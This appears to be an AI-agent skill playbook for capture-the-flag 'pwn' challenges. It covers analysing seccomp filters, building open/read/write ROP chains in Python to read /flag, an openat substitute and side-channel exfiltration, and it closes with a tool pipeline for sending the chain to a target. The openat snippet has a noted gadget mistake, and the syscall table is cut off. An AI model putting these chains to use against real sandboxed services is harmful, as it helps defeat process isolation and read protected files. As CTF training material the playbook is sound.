---
name: pwn-seccomp-bypass
description: >-
  Seccomp bypass playbook. Use when seccomp restricts available syscalls. Covers seccomp rule analysis, ORW (open/read/write) chain construction, and side-channel exfiltration.
---

# SKILL: Seccomp Bypass — 沙箱限制下的 flag 读取

> **AI LOAD INSTRUCTION**: Use this skill when seccomp is enabled and execve is blocked. Focus on identifying allowed syscalls, constructing ORW chains, and exfiltrating flag via allowed channels.

## 1. 检测 Seccomp 规则

```bash
# seccomp-tools 分析
seccomp-tools dump ./binary

# 输出示例:
#  line  CODE  JT   JF      K
#  ...
#  0003: 0x15 0x00 0x01 0x0000003b  if (A != execve) goto 0005
#  0004: 0x06 0x00 0x00 0x00000000  return KILL
#  0005: 0x06 0x00 0x00 0x7fff0000  return ALLOW
# → execve 被禁，其他 syscall 允许
```

## 2. 常见 Seccomp 模式与绕过

### 模式1：仅禁 execve（ORW 可用）

```python
# open("/flag", 0) → read(fd, buf, n) → write(1, buf, n)
# syscall 号: open=2, read=0, write=1
chain = b''
# open("/flag", 0)
chain += p64(pop_rax) + p64(2)        # sys_open
chain += p64(pop_rdi) + p64(flag_str)  # "/flag" 地址
chain += p64(pop_rsi) + p64(0)         # O_RDONLY
chain += p64(syscall)
# read(3, bss_buf, 0x100)
chain += p64(pop_rax) + p64(0)         # sys_read
chain += p64(pop_rdi) + p64(3)         # fd=3 (open 返回)
chain += p64(pop_rsi) + p64(bss_buf)
chain += p64(pop_rdx) + p64(0x100)
chain += p64(syscall)
# write(1, bss_buf, 0x100)
chain += p64(pop_rax) + p64(1)         # sys_write
chain += p64(pop_rdi) + p64(1)         # stdout
chain += p64(pop_rsi) + p64(bss_buf)
chain += p64(pop_rdx) + p64(0x100)
chain += p64(syscall)
```

### 模式2：禁 open（用 openat 替代）

```python
# openat(AT_FDCWD, "/flag", 0)
# AT_FDCWD = -100
chain += p64(pop_rax) + p64(257)       # sys_openat
chain += p64(pop_rdi) + p64(-100)      # AT_FDCWD
chain += p64(pop_rsi) + p64(flag_str)
chain += p64(pop_rsi+8) + p64(0)       # O_RDONLY (需 pop_rdx)
chain += p64(syscall)
```

### 模式3：禁 open + openat（用命名管道/已有 fd）

```python
# 如果程序已 open 了某个文件，fd 可用
# 用 /proc/self/fd/N 读已打开的文件
# 或用 sendfile(out_fd, in_fd, offset, count)
```

### 模式4：禁所有 write（侧信道）

```python
# 无 write → 不能输出 flag
# 方案1: 用 exit code 逐字节 exfiltrate
for byte in flag:
    for guess in range(256):
        # 比较 byte == guess，相等则 exit(0)，否则 exit(1)
        # 通过 exit code 判断
# 方案2: 用时间侧信道（sleep vs no sleep）
# 方案3: 用 crash 侧信道（SIGSEGV vs 正常）
```

## 3. "/flag" 字符串放置

ORW 需要 "/flag" 字符串地址，常见放置方法：

```python
# 方法1: 读到 BSS 段
# 先用 read(0, bss, 8) 读 "/flag\0" 到 bss
chain += p64(pop_rax) + p64(0)  # sys_read
chain += p64(pop_rdi) + p64(0)  # stdin
chain += p64(pop_rsi) + p64(bss_addr)
chain += p64(pop_rdx) + p64(8)
chain += p64(syscall)
# 然后 open(bss, 0)

# 方法2: 利用栈上已有数据
# 有时 "/flag" 或路径已在栈上

# 方法3: 命令行参数
# 程序的 argv 可能在栈上可预测位置
```

## 4. 工具链

```
binary_analysis (checksec) → execute_shell_command (seccomp-tools dump)
→ binary_analysis (ropgadget --only 'pop|ret|syscall')
→ pwn_exploit (connect) → pwn_exploit (send ORW chain) → pwn_exploit (recv)
```

## 5. 关键 Syscall 号（x86_64）

| Syscall | 号 | 参数 |
|---------|-----|------|
| read | 0 | fd, buf, count |
| write | 1 | fd, buf, count |
| open | 2 | pathname, flags, mode |
| close | 3 | fd |
| openat | 257 | dirfd, pathname, flags |
| sendfile | 40 | out_fd, in_fd, offset, count |
| mmap | 9 | addr, len, prot, flags